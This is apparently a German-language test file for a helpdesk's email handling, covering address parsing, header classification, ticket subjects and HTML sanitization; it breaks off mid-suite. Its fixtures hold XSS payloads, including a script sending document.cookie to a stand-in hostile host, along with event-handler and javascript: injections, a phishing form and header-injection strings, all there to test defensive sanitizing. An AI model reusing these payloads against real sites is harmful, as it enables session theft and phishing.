import { describe, expect, it } from "vitest";
import { parseEnv } from "@/lib/env";
import { exceedsNestingDepth, htmlToText, MAX_HTML_NESTING_DEPTH, replaceInlineImages, sanitizeEmailHtml, sanitizeRichText, stripControlChars } from "@/lib/html";
import { NOTIFICATION_TYPE_LABEL, notificationTarget } from "@/lib/labels";
import { domainOf, fromGraphRecipient, isPublicMailDomain, normalizeAddress, parseAddress, parseStoredRecipients, splitDisplayName, uniqueAddresses } from "./addresses";
import { composeMailHtml, normalizeRecipients, renderSignature, wrapMailDocument } from "./compose";
import { BODY_OMITTED_TEXT, cleanSubject, limitHtml, MAX_RAW_BODY_CHARS, parseGraphMessage, referencedContentIds, renderMailBody } from "./content";
import { GraphError, GraphMailClient, resetGraphTokenCache, setGraphSleep, tokenRoles, type GraphMessage } from "./graph";
import { buildHeaderMap, classifyAutomaticMail, headerMapFromSummary, normalizeMessageId, parseMessageIds, summarizeHeaders } from "./headers";
import { isAlreadyStored } from "./inbound";
import { composeForwardHtml } from "./forward";
import { buildForwardSubject, buildOutboundSubject, findTicketNumbers, stripReplyPrefixes, stripTicketTokens, ticketSubjectFromMail, ticketToken } from "./subject";

describe("Konfiguration der E-Mail-Anbindung", () => {
  const base = { DATABASE_URL: "postgresql://x/y", NODE_ENV: "test" };
  const entra = { ENTRA_TENANT_ID: "tenant", ENTRA_CLIENT_ID: "client", ENTRA_CLIENT_SECRET: "geheim" };

  it("ist ohne MAIL_MAILBOX ausgeschaltet", () => {
    expect(parseEnv(base).mail).toBeNull();
    expect(parseEnv({ ...base, MAIL_MAILBOX: "" }).mail).toBeNull();
    expect(parseEnv({ ...base, ...entra }).mail).toBeNull();
  });
  it("übernimmt die Zugangsdaten der Anmeldung als Vorgabe und erlaubt eigene", () => {
    const withDefaults = parseEnv({ ...base, ...entra, MAIL_MAILBOX: "Support@Xperteer.DE" });
    expect(withDefaults.mail).toEqual({ mailbox: "support@xperteer.de", tenantId: "tenant", clientId: "client", clientSecret: "geheim", graphBaseUrl: "https://graph.microsoft.com/v1.0", loginBaseUrl: "https://login.microsoftonline.com" });
    expect(withDefaults).toMatchObject({ MAIL_SYNC_INTERVAL_SECONDS: 60, MAIL_TICKET_TAG: "SD", MAIL_MAX_ATTACHMENTS_MB: 20 });
    const own = parseEnv({ ...base, ...entra, MAIL_MAILBOX: "support@xperteer.de", MAIL_GRAPH_CLIENT_ID: "mail-app", MAIL_GRAPH_CLIENT_SECRET: "mail-geheim", MAIL_GRAPH_BASE_URL: "http://127.0.0.1:9999/v1.0/" });
    expect(own.mail).toMatchObject({ tenantId: "tenant", clientId: "mail-app", clientSecret: "mail-geheim", graphBaseUrl: "http://127.0.0.1:9999/v1.0" });
  });
  it("meldet fehlende Zugangsdaten und ungültige Werte beim Start verständlich", () => {
    expect(() => parseEnv({ ...base, MAIL_MAILBOX: "support@xperteer.de" })).toThrow(/MAIL_MAILBOX ist gesetzt, aber die Zugangsdaten für Microsoft Graph sind unvollständig\. Es fehlt: MAIL_GRAPH_TENANT_ID \(oder ENTRA_TENANT_ID\), MAIL_GRAPH_CLIENT_ID/);
    expect(() => parseEnv({ ...base, ENTRA_TENANT_ID: "t", ENTRA_CLIENT_ID: "c", MAIL_MAILBOX: "support@xperteer.de" })).toThrow(/Es fehlt: MAIL_GRAPH_CLIENT_SECRET \(oder ENTRA_CLIENT_SECRET\)/);
    expect(() => parseEnv({ ...base, ...entra, MAIL_MAILBOX: "kein-postfach" })).toThrow(/MAIL_MAILBOX/);
    expect(() => parseEnv({ ...base, MAIL_SYNC_INTERVAL_SECONDS: "10" })).toThrow(/MAIL_SYNC_INTERVAL_SECONDS/);
    expect(() => parseEnv({ ...base, MAIL_TICKET_TAG: "sd" })).toThrow(/MAIL_TICKET_TAG/);
    expect(() => parseEnv({ ...base, MAIL_TICKET_TAG: "ZULANGESKUERZEL" })).toThrow(/MAIL_TICKET_TAG/);
    expect(parseEnv({ ...base, MAIL_TICKET_TAG: "XP24" }).MAIL_TICKET_TAG).toBe("XP24");
  });
  it("verlangt in Produktion verschlüsselte Endpunkte", () => {
    const prod = { ...base, ...entra, NODE_ENV: "production", APP_ENV: "production", APP_URL: "https://desk.xperteer.de", MAIL_MAILBOX: "support@xperteer.de" };
    expect(parseEnv(prod).mail).not.toBeNull();
    expect(() => parseEnv({ ...prod, MAIL_GRAPH_BASE_URL: "http://graph.intern/v1.0" })).toThrow(/In Produktion muss MAIL_GRAPH_BASE_URL mit https:\/\/ beginnen/);
    expect(() => parseEnv({ ...prod, MAIL_LOGIN_BASE_URL: "http://login.intern" })).toThrow(/In Produktion muss MAIL_LOGIN_BASE_URL mit https:\/\/ beginnen/);
  });
});

describe("E-Mail-Adressen", () => {
  it("normalisiert und prüft Adressen", () => {
    expect(normalizeAddress("  Anna.Albrecht@Alpha.Example ")).toBe("anna.albrecht@alpha.example");
    expect(normalizeAddress("<o'brien+tag@sub.firma.co.uk>")).toBe("o'brien+tag@sub.firma.co.uk");
    for (const bad of ["", "kein-at", "a@b", "a b@c.de", "a@b@c.de", "a@-b.de", "a@b..de", "x@y.de\nBcc: z@y.de", "a,b@c.de", `${"a".repeat(65)}@b.de`, null, undefined]) {
      expect(normalizeAddress(bad as string), String(bad)).toBeNull();
    }
  });
  it("zerlegt Anzeigename und Adresse", () => {
    expect(parseAddress('"Albrecht, Anna" <Anna@Alpha.example>')).toEqual({ address: "anna@alpha.example", name: "Albrecht, Anna" });
    expect(parseAddress("anna@alpha.example")).toEqual({ address: "anna@alpha.example", name: null });
    expect(parseAddress("anna@alpha.example <anna@alpha.example>")).toEqual({ address: "anna@alpha.example", name: null });
    expect(parseAddress("Kaputt <kein-at>")).toBeNull();
    expect(fromGraphRecipient({ emailAddress: { address: "X@Y.de", name: "Evil‮Name\u0000" } })).toEqual({ address: "x@y.de", name: "EvilName" });
    expect(fromGraphRecipient({ emailAddress: { address: "kaputt" } })).toBeNull();
    expect(fromGraphRecipient(null)).toBeNull();
    expect(domainOf("a@B.Example")).toBe("b.example");
  });
  it("bereinigt Listen: gültig, eindeutig, begrenzt, ohne ausgeschlossene Adressen", () => {
    expect(uniqueAddresses(["A@x.de", "a@x.de", "kaputt", null, "b@x.de", "support@x.de", "c@x.de"], ["SUPPORT@x.de"], 3)).toEqual(["a@x.de", "b@x.de", "c@x.de"]);
    expect(parseStoredRecipients([{ address: "A@x.de", name: "A" }, { address: "kaputt" }, "x", null, { name: "ohne" }])).toEqual([{ address: "a@x.de", name: "A" }]);
    expect(parseStoredRecipients("kein array")).toEqual([]);
  });
  it("leitet Namen für neue Ansprechpartner ab", () => {
    expect(splitDisplayName("Anna Albrecht", "a@x.de")).toEqual({ firstName: "Anna", lastName: "Albrecht" });
    expect(splitDisplayName("Albrecht, Anna Maria", "a@x.de")).toEqual({ firstName: "Anna Maria", lastName: "Albrecht" });
    expect(splitDisplayName("Dr. Anna von Albrecht (Alpha GmbH)", "a@x.de")).toEqual({ firstName: "Dr. Anna von", lastName: "Albrecht" });
    expect(splitDisplayName(null, "bert.neumann@beta.example")).toEqual({ firstName: "Bert", lastName: "Neumann" });
    expect(splitDisplayName("einkauf@beta.example", "einkauf@beta.example")).toEqual({ firstName: null, lastName: "Einkauf" });
    expect(splitDisplayName("", "12345@beta.example")).toEqual({ firstName: null, lastName: "12345" });
  });
  it("kennt öffentliche Freemail-Domains", () => {
    for (const d of ["gmail.com", "Outlook.com", "gmx.de", "web.de", "t-online.de", "icloud.com"]) expect(isPublicMailDomain(d), d).toBe(true);
    expect(isPublicMailDomain("xperteer.de")).toBe(false);
  });
  it("prüft die Empfänger einer Antwort", () => {
    expect(normalizeRecipients({ to: [" Anna@Alpha.example", "anna@alpha.example"], cc: ["chef@alpha.example", "ANNA@alpha.example"] }, "support@x.de")).toEqual({ to: ["anna@alpha.example"], cc: ["chef@alpha.example"] });
    expect(() => normalizeRecipients({ to: [], cc: ["a@x.de"] }, "support@x.de")).toThrow(/mindestens ein Empfänger/);
    expect(() => normalizeRecipients({ to: ["a@x.de"], cc: ["Support@X.de"] }, "support@x.de")).toThrow(/Support-Postfach selbst/);
    expect(() => normalizeRecipients({ to: ["a@x.de\r\nBcc: b@x.de"], cc: [] }, "support@x.de")).toThrow(/keine gültige E-Mail-Adresse/);
  });
});

describe("Kopfzeilen: automatische Nachrichten erkennen", () => {
  const classify = (headers: Record<string, string>, from = "anna@alpha.example", subject = "Betreff") =>
    classifyAutomaticMail({ headers: buildHeaderMap(Object.entries(headers).map(([name, value]) => ({ name, value }))), fromAddress: from, subject });

  it("lässt gewöhnliche Nachrichten durch", () => {
    expect(classify({})).toEqual({ automatic: false, deliveryFailure: false, reason: null });
    expect(classify({ "Auto-Submitted": "no" }).automatic).toBe(false);
    expect(classify({ "AUTO-SUBMITTED": "No; x=y" }).automatic).toBe(false);
    expect(classify({ "X-Auto-Response-Suppress": "None" }).automatic).toBe(false);
    expect(classify({ Precedence: "first-class", "Return-Path": "<anna@alpha.example>", "Content-Type": "multipart/alternative" }).automatic).toBe(false);
    expect(classify({}, "noreplyfan@alpha.example").automatic).toBe(false);
    expect(classify({}, "norbert.reply@alpha.example").automatic).toBe(false);
    expect(classify({}, "postmaster@alpha.example", "Frage zur Zustellung")).toMatchObject({ automatic: true, deliveryFailure: false });
  });
  it("erkennt automatische Antworten, Listen und Systemabsender", () => {
    const cases: [Record<string, string>, string?][] = [
      [{ "Auto-Submitted": "auto-replied" }],
      [{ "auto-submitted": "auto-generated; owner-email=x" }],
      [{ "X-Auto-Response-Suppress": "DR, OOF, AutoReply" }],
      [{ "X-Autoreply": "yes" }],
      [{ "X-Autorespond": "" }],
      [{ Precedence: "BULK" }],
      [{ Precedence: "junk" }],
      [{ Precedence: "list" }],
      [{ "List-Id": "<news.alpha.example>" }],
      [{ "List-Unsubscribe": "<mailto:x@y.de>" }],
      [{ "Return-Path": "<>" }],
      [{ "Return-Path": " < > " }],
      [{ "Content-Type": 'multipart/report; report-type="disposition-notification"' }],
      [{}, "MAILER-DAEMON@mx.alpha.example"],
      [{}, "no-reply@alpha.example"],
      [{}, "noreply+abc123@alpha.example"],
      [{}, "do_not_reply@alpha.example"],
      [{}, "donotreply@alpha.example"],
    ];
    for (const [headers, from] of cases) {
      const verdict = classify(headers, from);
      expect(verdict.automatic, JSON.stringify([headers, from])).toBe(true);
      expect(verdict.reason, JSON.stringify([headers, from])).toEqual(expect.any(String));
    }
  });
  it("unterscheidet Unzustellbarkeitsberichte von Abwesenheitsnotizen und Zustellbestätigungen", () => {
    const dsn = { "Content-Type": "multipart/report; report-type=delivery-status; boundary=abc" };
    expect(classify(dsn, "postmaster@x.de", "Undeliverable: Ihr Ticket")).toEqual({ automatic: true, deliveryFailure: true, reason: "Unzustellbarkeitsbericht" });
    expect(classify({ "X-Failed-Recipients": "a@b.de" }, "mailer-daemon@x.de", "Mail delivery failed: returning message to sender").deliveryFailure).toBe(true);
    expect(classify({ "X-MS-Exchange-Message-Is-Ndr": "" }, "MicrosoftExchange329e71ec88ae4615bbc36ab6ce41109e@x.de", "Unzustellbar: AW: Ticket").deliveryFailure).toBe(true);
    expect(classify({}, "MAILER-DAEMON@x.de", "failure notice").deliveryFailure).toBe(true);
    expect(classify({ "Return-Path": "<>" }, "system@x.de", "Returned mail: see transcript for details").deliveryFailure).toBe(true);
    // Keine Fehlschläge:
    expect(classify(dsn, "postmaster@x.de", "Delivery delayed: Ihr Ticket").deliveryFailure).toBe(false);
    expect(classify(dsn, "postmaster@x.de", "Zugestellt: Ihr Ticket").deliveryFailure).toBe(false);
    expect(classify({ "Auto-Submitted": "auto-replied", "Return-Path": "<>" }, "anna@alpha.example", "Automatische Antwort: Ihr Ticket")).toMatchObject({ automatic: true, deliveryFailure: false });
    expect(classify({ "Content-Type": "multipart/report; report-type=disposition-notification" }, "anna@alpha.example", "Gelesen: Ihr Ticket").deliveryFailure).toBe(false);
  });
  it("liest Message-IDs aus In-Reply-To und References", () => {
    expect(normalizeMessageId(" <abc@x.de> ")).toBe("<abc@x.de>");
    expect(normalizeMessageId("abc@x.de")).toBe("<abc@x.de>");
    expect(normalizeMessageId("Antwort auf <abc@x.de> (Kommentar)")).toBe("<abc@x.de>");
    expect(normalizeMessageId("zwei wörter")).toBeNull();
    expect(normalizeMessageId("")).toBeNull();
    expect(parseMessageIds("<a@x.de>\r\n <b@x.de>,<a@x.de> kaputt <c@x.de>")).toEqual(["<a@x.de>", "<b@x.de>", "<c@x.de>"]);
    expect(parseMessageIds(null)).toEqual([]);
    expect(parseMessageIds(Array.from({ length: 80 }, (_, i) => `<m${i}@x.de>`).join(" "))).toHaveLength(50);
  });
  it("fasst Kopfzeilen zusammen und stellt sie wieder her", () => {
    const map = buildHeaderMap([
      { name: "Received", value: "from a by b" },
      { name: "AUTO-Submitted", value: "auto-replied" },
      { name: "Subject", value: "geheim" },
      { name: "References", value: "<a@x.de>\r\n\t<b@x.de>" },
    ]);
    const summary = summarizeHeaders(map);
    expect(summary).toEqual({ "auto-submitted": "auto-replied", references: "<a@x.de> <b@x.de>" });
    expect(classifyAutomaticMail({ headers: headerMapFromSummary(summary), fromAddress: "a@x.de", subject: "x" }).automatic).toBe(true);
    expect(headerMapFromSummary(null).size).toBe(0);
    expect(headerMapFromSummary(["x"]).size).toBe(0);
  });
});

describe("Betreff und Ticketkennung", () => {
  it("liest Ticketkennungen großzügig, schreibt sie einheitlich", () => {
    expect(ticketToken("SD", 1042)).toBe("[SD-1042]");
    expect(findTicketNumbers("AW: Problem [SD-1042]", "SD")).toEqual([1042]);
    expect(findTicketNumbers("[sd - 7] und [SD-1042] und nochmal [SD-7]", "SD")).toEqual([7, 1042]);
    expect(findTicketNumbers("SD-1042 ohne Klammern, [XY-5], [SD-abc], [SD-0], [SD-99999999999]", "SD")).toEqual([]);
    expect(findTicketNumbers("[A.B-5]", "A.B")).toEqual([5]);
    expect(findTicketNumbers("[AxB-5]", "A.B")).toEqual([]);
    expect(stripTicketTokens("Problem [SD-1042] mit [SD-7] Druck", "SD")).toBe("Problem mit Druck");
  });
  it("entfernt Antwort- und Weiterleitungspräfixe", () => {
    expect(stripReplyPrefixes("AW: RE: Fwd: WG:  Antwort: Re[2]: AW (3): Druckproblem")).toBe("Druckproblem");
    expect(stripReplyPrefixes("Re : Re：Thema")).toBe("Thema");
    expect(stripReplyPrefixes("Reklamation: Lieferung")).toBe("Reklamation: Lieferung");
    expect(stripReplyPrefixes("Awesome: neu")).toBe("Awesome: neu");
    expect(stripReplyPrefixes("")).toBe("");
  });
  it("bildet den Betreff einer Weiterleitung: „WG:“, Ticketkennung genau einmal, Länge begrenzt", () => {
    const base = { ticketNumber: 1042, tag: "SD" };
    expect(buildForwardSubject({ ...base, ticketSubject: "Lieferscheindruck verschoben" })).toBe("WG: Lieferscheindruck verschoben [SD-1042]");
    expect(buildForwardSubject({ ...base, ticketSubject: "AW: [SD-1042] Re: Druckproblem" })).toBe("WG: Druckproblem [SD-1042]");
    expect(buildForwardSubject({ ...base, ticketSubject: "AW:" })).toBe("WG: Weitergeleitete Anfrage [SD-1042]");
    const long = buildForwardSubject({ ...base, ticketSubject: "x".repeat(400) });
    expect(long.length).toBeLessThanOrEqual(250);
    expect(long.endsWith(" [SD-1042]")).toBe(true);
  });
  it("setzt den Inhalt einer Weiterleitung zusammen: eigener Text, Signatur, Zitat mit Kopf – maskiert und bereinigt", () => {
    const html = composeForwardHtml({
      ownHtml: "<p>Bitte prüfen.</p>",
      signature: "<p>Gruß Ben</p>",
      subject: 'Druck <script>alert(1)</script> "kaputt"',
      quotes: [{ from: { name: "Anna <Albrecht>", address: "anna@alpha.example" }, sentAt: new Date("2026-10-18T07:05:00Z"), bodyHtml: '<p>Siehe <img src="/api/v1/attachments/a1?inline=1" alt="Bild"></p><script>x()</script>' }],
    });
    expect(html.indexOf("Bitte prüfen.")).toBeLessThan(html.indexOf("Gruß Ben"));
    expect(html.indexOf("Gruß Ben")).toBeLessThan(html.indexOf("Weitergeleitete Nachricht"));
    expect(html).toContain("<strong>Von:</strong> Anna &lt;Albrecht&gt; &lt;anna@alpha.example&gt;");
    expect(html).toContain("<strong>Gesendet:</strong> 18.10.2026 09:05");
    expect(html).toContain("[Bild: Bild]");
    expect(html).not.toMatch(/<script|<img/);
    // Ohne eigenen Text: nur Signatur und Zitat.
    const bare = composeForwardHtml({ ownHtml: "", signature: "", subject: "x", quotes: [] });
    expect(bare).toBe("");
  });
  it("bildet den Betreff ausgehender Antworten ohne Stapeln", () => {
    const base = { ticketSubject: "Lieferscheindruck verschoben", ticketNumber: 1042, tag: "SD" };
    expect(buildOutboundSubject(base)).toBe("Lieferscheindruck verschoben [SD-1042]");
    expect(buildOutboundSubject({ ...base, threadSubject: "Druckproblem" })).toBe("AW: Druckproblem [SD-1042]");
    expect(buildOutboundSubject({ ...base, threadSubject: "AW: Re: AW: Druckproblem [SD-1042]" })).toBe("AW: Druckproblem [SD-1042]");
    expect(buildOutboundSubject({ ...base, threadSubject: "[SD-1042] AW: [sd-1042] Re: Druckproblem [SD-999]" })).toBe("AW: Druckproblem [SD-1042]");
    // Mehrere Runden bleiben stabil.
    let subject = buildOutboundSubject({ ...base, threadSubject: "Druckproblem" });
    for (let i = 0; i < 5; i++) subject = buildOutboundSubject({ ...base, threadSubject: `Re: ${subject}` });
    expect(subject).toBe("AW: Druckproblem [SD-1042]");
    expect(buildOutboundSubject({ ...base, threadSubject: "" })).toBe("AW: Lieferscheindruck verschoben [SD-1042]");
    expect(buildOutboundSubject({ ...base, ticketSubject: "AW: [SD-1042]", threadSubject: "Re:" })).toBe("AW: Ihre Anfrage [SD-1042]");
    const long = buildOutboundSubject({ ...base, threadSubject: "x".repeat(600) });
    expect(long.length).toBeLessThanOrEqual(250);
    expect(long.endsWith("… [SD-1042]")).toBe(true);
    expect(findTicketNumbers(long, "SD")).toEqual([1042]);
  });
  it("bildet den Betreff neuer Tickets aus E-Mails", () => {
    expect(ticketSubjectFromMail("WG: AW: Service Layer liefert 401 [SD-7]", "SD")).toBe("Service Layer liefert 401");
    expect(ticketSubjectFromMail("  Mehrere   Leerzeichen\tund\u0000Steuerzeichen ", "SD")).toBe("Mehrere Leerzeichen und Steuerzeichen");
    expect(ticketSubjectFromMail("", "SD")).toBe("(Kein Betreff)");
    expect(ticketSubjectFromMail(null, "SD")).toBe("(Kein Betreff)");
    expect(ticketSubjectFromMail("AW: Hi", "SD")).toBe("E-Mail: Hi");
    expect(ticketSubjectFromMail("y".repeat(400), "SD").length).toBe(250);
  });
});

describe("HTML aus E-Mails", () => {
  const hostile = `<html><head><title>Geheimer Titel</title><meta http-equiv="refresh" content="0;url=https://boese.example"><link rel="stylesheet" href="https://boese.example/x.css">
    <style>body{background:url(https://tracker.example/bg.png)} .x{position:fixed}</style></head>
    <body onload="steal()" background="https://tracker.example/b.png">
    <div style="position:fixed;top:0;left:0;width:100%;height:100%;background:#fff">Überlagerung</div>
    <p style="display:none">versteckter Text</p>
    <script>fetch("https://boese.example/"+document.cookie)</script>
    <img src="https://tracker.example/pixel.gif?u=42" width="1" height="1">
    <img src="//tracker.example/protokollrelativ.png" alt="">
    <img src="http://cdn.example/logo.png" alt='Logo "Alpha" <b>fett</b>'>
    <img src="data:image/svg+xml;base64,PHN2Zy8+" alt="Daten-URL">
    <img src=x onerror="alert(1)" alt="kaputt">
    <img src="cid:bild1@firma" alt="Screenshot"><img src="CID:%3Cbild2%40firma%3E"><img src="cid:unbekannt" alt="Fehlt">
    <img src="/api/v1/attachments/fremder-anhang?inline=1" alt="einschleusen">
    <a href="javascript:alert(1)">js</a> <a href="JaVaScRiPt:alert(1)">js2</a> <a href="data:text/html,<script>x</script>">data</a> <a href="vbscript:x">vb</a>
    <a href="https://ok.example/pfad?a=1&amp;b=2" onclick="x()" style="color:red" target="_self">Link</a> <a href="mailto:anna@alpha.example">Mail</a>
    <iframe src="https://boese.example"></iframe><object data="x.swf">Objekt</object><embed src="x.swf">
    <form action="https://phish.example/login"><input type="password" name="pw"><button>Anmelden</button><textarea>vorgefüllt</textarea></form>
    <svg onload="alert(1)"><script>alert(2)</script><text>SVG-Text</text></svg><math><mi>x</mi></math>
    <video src="https://boese.example/v.mp4" autoplay></video><audio src="https://boese.example/a.mp3"></audio>
    <!--[if mso]><p>Kommentarinhalt</p><![endif]--><o:p>Office-Absatz</o:p>
    <table><tr><td colspan="2" background="https://tracker.example/td.png" style="background:url(https://tracker.example/t.png)">Zelle</td></tr></table>
    <base href="https://boese.example/"><p>Sichtbarer Text &amp; mehr</p></body></html>`;

  it("reduziert feindliches HTML auf Textformatierung und lädt nichts nach", () => {
    const clean = sanitizeEmailHtml(hostile, { resolveCid: (cid) => (cid === "bild1@firma" ? "/api/v1/attachments/att-1?inline=1" : cid === "bild2@firma" ? "/api/v1/attachments/att-2?inline=1" : null) });
    // Kein aktiver Inhalt, keine Styles, keine Formulare, keine eingebetteten Dokumente.
    expect(clean).not.toMatch(/<script|<style|<iframe|<object|<embed|<form|<input|<button|<textarea|<svg|<math|<video|<audio|<base|<link|<meta|<title|<o:p/i);
    expect(clean).not.toMatch(/onload|onerror|onclick|style=|background=|javascript:|vbscript:|data:|position:fixed|display:none/i);
    // Keine entfernten Ressourcen: kein fremder Host bleibt als Bildquelle, nichts vom Tracker bleibt übrig.
    expect(clean).not.toMatch(/tracker\.example|cdn\.example|boese\.example|fremder-anhang|document\.cookie|alert\(/);
    expect([...clean.matchAll(/<img [^>]*>/g)].map((m) => m[0])).toEqual([
      '<img src="/api/v1/attachments/att-1?inline=1" alt="Screenshot" />',
      '<img src="/api/v1/attachments/att-2?inline=1" alt="" />',
    ]);
    // Entfernte Bilder: Alternativtext statt Bild (maskiert); Zählpixel ohne Alternativtext entfallen ersatzlos.
    expect(clean).toContain('[Bild: Logo "Alpha" &lt;b&gt;fett&lt;/b&gt;]');
    expect(clean).toContain("[Bild: Daten-URL]");
    expect(clean).toContain("[Bild: kaputt]");
    expect(clean).toContain("[Bild: Fehlt]");
    expect(clean).toContain("[Bild: einschleusen]");
    // Versteckte und überlagernde Inhalte verlieren ihre Tarnung – der Text wird sichtbar.
    expect(clean).toContain("<div>Überlagerung</div>");
    expect(clean).toContain("<p>versteckter Text</p>");
    // Erhalten: Text, Tabellen, sichere Links (immer in neuem Tab, ohne Referrer).
    expect(clean).toContain("<p>Sichtbarer Text &amp; mehr</p>");
    expect(clean).toContain('<td colspan="2">Zelle</td>');
    expect(clean).toContain('<a href="https://ok.example/pfad?a=1&amp;b=2" target="_blank" rel="noopener noreferrer nofollow">Link</a>');
    expect(clean).not.toContain("_self");
    // Links mit verbotenem Protokoll verlieren ihr Ziel.
    expect(clean).toContain('<a rel="noopener noreferrer nofollow" target="_blank">js</a>');
    expect(clean).toContain('<a href="mailto:anna@alpha.example" rel="noopener noreferrer nofollow" target="_blank">Mail</a>');
    expect(clean).toContain("Anmelden"); // Beschriftung bleibt als Text, das Formular nicht
    expect(clean).not.toMatch(/Geheimer Titel|Kommentarinhalt|vorgefüllt|SVG-Text|Objekt/);
    // Zweimal bereinigen ändert nichts mehr (auch nicht durch die Bereinigung der Ticketnachricht).
    expect(sanitizeEmailHtml(clean, { resolveCid: () => null })).not.toMatch(/<img/);
    expect(sanitizeRichText(clean)).toBe(clean);
  });
  it("entfernt Steuerzeichen, die sich nicht speichern lassen oder Prüfungen unterlaufen könnten", () => {
    // U+0000 lehnt PostgreSQL in Text- und JSON-Spalten ab: Eine einzige solche E-Mail wäre sonst nie speicherbar.
    expect(sanitizeEmailHtml("<p>a\u0000b\u0008c\u001fd</p>")).toBe("<p>abcd</p>");
    expect(sanitizeRichText("<p>Zeile\tmit\nUmbruch\r\nund\u0000Null</p>")).toBe("<p>Zeile\tmit\nUmbruch\r\nundNull</p>");
    expect(renderMailBody({ html: null, text: "Text\u0000 mit\u0007 Steuerzeichen" })).toBe("<p>Text mit Steuerzeichen</p>");
    expect(htmlToText("<p>a\u0000b</p>")).toBe("ab");
    expect(stripControlChars("a\u0000\u007fb\tc\nd")).toBe("ab\tc\nd");
    // Steuerzeichen werden VOR der Bereinigung entfernt – ein so getarntes Skript oder Protokoll fällt der Prüfung zum Opfer.
    const disguised = sanitizeEmailHtml('<scr\u0000ipt>alert(1)</scr\u0000ipt><a href="java\u0000script:alert(1)">x</a><p>ok</p>');
    expect(disguised).not.toMatch(/script|alert/);
    expect(disguised).toContain("<p>ok</p>");
    expect(sanitizeEmailHtml("<p>&#0;&#x0;</p>")).not.toContain("\u0000");
    // Adressen, Message-IDs und Kopfzeilen ebenso.
    expect(normalizeAddress("an\u0000na@alpha.example")).toBeNull();
    expect(fromGraphRecipient({ emailAddress: { address: "anna@alpha.example", name: "An\u0000na" } })).toEqual({ address: "anna@alpha.example", name: "Anna" });
    expect(normalizeMessageId("<a\u0000b@x.de>")).toBeNull();
    expect(parseMessageIds("<a\u0000b@x.de> <ok@x.de>")).toEqual(["<ok@x.de>"]);
    expect(summarizeHeaders(buildHeaderMap([{ name: "Auto-Submitted", value: "auto\u0000-replied\u0001" }]))).toEqual({ "auto-submitted": "auto -replied" });
  });
  it("übernimmt eingebettete Bilder nur mit aufgelöster, interner Adresse", () => {
    const html = '<p><img src="cid:a" alt="A"><img src="cid:b" alt="B"></p>';
    expect(sanitizeEmailHtml(html)).toBe("<p><span>[Bild: A]</span><span>[Bild: B]</span></p>");
    // Ein Resolver kann keine fremde Adresse einschleusen.
    expect(sanitizeEmailHtml(html, { resolveCid: () => "https://boese.example/x.png" })).toBe("<p><span>[Bild: A]</span><span>[Bild: B]</span></p>");
    expect(sanitizeEmailHtml(html, { resolveCid: (cid) => (cid === "a" ? "/api/v1/attachments/1?inline=1" : null) })).toBe('<p><img src="/api/v1/attachments/1?inline=1" alt="A" /><span>[Bild: B]</span></p>');
    expect([...referencedContentIds({ html: '<img src="cid:Bild1@Firma"><IMG SRC=\'CID:%3Cx%40y%3E\'> cid:im-text', text: null })]).toEqual(["bild1@firma", "x@y", "im-text"]);
  });
  it("lässt im Editor nur eingebettete Anhänge als Bilder zu und ersetzt sie in ausgehenden E-Mails", () => {
    const stored = '<p>Siehe <img src="/api/v1/attachments/abc-123?inline=1" alt="Screenshot" /></p>';
    expect(sanitizeRichText(stored)).toBe(stored);
    expect(sanitizeRichText('<img src="/api/v1/attachments/abc?inline=1&x=1"><img src="/api/v1/attachments/../../admin?inline=1"><img src="https://x.example/a.png"><img>')).toBe("");
    expect(replaceInlineImages(stored)).toBe("<p>Siehe <span>[Bild: Screenshot]</span></p>");
    expect(composeMailHtml(stored, "<p>Gruß</p>")).toBe('<p>Siehe <span>[Bild: Screenshot]</span></p><br /><div><span data-type="sd-signature"></span><p>Gruß</p><span data-type="sd-signature-end"></span></div>');
    expect(composeMailHtml("<p>Ohne Signatur</p>", "")).toBe("<p>Ohne Signatur</p>");
    expect(wrapMailDocument("<p>x</p>")).toMatch(/^<!DOCTYPE html><html><head><meta [^>]*charset=utf-8[^>]*>.*<\/head><body[^>]*><p>x<\/p><\/body><\/html>$/);
  });
  it("wandelt reine Textnachrichten sicher in HTML um", () => {
    const html = renderMailBody({ html: null, text: 'Hallo,\r\n\r\n<script>alert(1)</script> & "Zitat"\r\nzweite Zeile\r\n\r\n> zitiert\r\n' });
    expect(html).toBe("<p>Hallo,</p><p>&lt;script&gt;alert(1)&lt;/script&gt; &amp; \"Zitat\"<br />zweite Zeile</p><p>&gt; zitiert</p>");
    expect(htmlToText(html)).toBe('Hallo,\n<script>alert(1)</script> & "Zitat"\nzweite Zeile\n> zitiert');
    expect(renderMailBody({ html: null, text: "" })).toBe("<p></p>");
    expect(renderMailBody({ html: "<p>x</p><script>1</script>", text: null })).toBe("<p>x</p>");
  });
  it("kürzt überlange Nachrichten mit sichtbarem Hinweis und gültigem HTML", () => {
    const long = sanitizeRichText(`<div><p>Anfang</p>${'<p>Absatz mit <a href="https://x.example/sehr/langer/pfad">Link</a></p>'.repeat(500)}</div>`);
    const limited = limitHtml(long, 1000, "Gekürzt <b>!</b>");
    expect(limited.length).toBeLessThan(1200);
    expect(limited.endsWith("<p><em>Gekürzt &lt;b&gt;!&lt;/b&gt;</em></p>")).toBe(true);
    expect(limited).toContain("<p>Anfang</p>");
    expect(sanitizeRichText(limited)).toBe(limited); // ausgewogen und sauber
    expect(limitHtml("<p>kurz</p>", 1000, "x")).toBe("<p>kurz</p>");
  });
  it("lässt in E-Mails nur absolute Linkziele zu – relative würden auf den ServiceDesk selbst zeigen", () => {
    const html =
      '<a href="/api/v1/auth/logout">Abmelden</a> <a href="#oben">Anker</a> <a href="admin/benutzer">relativ</a> <a href="https:boese.example">ohne Schrägstriche</a> <a href="//boese.example/x">protokollrelativ</a> ' +
      '<a href="\\\\boese.example\\x">UNC</a> <a href=" HTTPS://ok.example/Pfad ">ok</a> <a href="mailto:anna@alpha.example">mail</a> <a href="tel:+49301234">tel</a> <a href="ftp://x.example/y">ftp</a> <a href="file:///etc/passwd">datei</a>';
    const clean = sanitizeEmailHtml(html);
    expect([...clean.matchAll(/href="([^"]*)"/g)].map((m) => m[1])).toEqual(["HTTPS://ok.example/Pfad", "mailto:anna@alpha.example", "tel:+49301234"]);
    // Der Linktext bleibt erhalten, nur das Ziel entfällt.
    for (const text of ["Abmelden", "Anker", "relativ", "ohne Schrägstriche", "protokollrelativ", "UNC", "ftp", "datei"]) expect(clean).toContain(`<a rel="noopener noreferrer nofollow" target="_blank">${text}</a>`);
    // Im Editor der Mitarbeiter bleiben relative Links wie bisher möglich (z. B. Verweis auf ein anderes Ticket).
    expect(sanitizeRichText('<a href="/tickets/1042">Ticket</a>')).toContain('href="/tickets/1042"');
  });
  it("übernimmt colspan/rowspan nur als kleine Zahl", () => {
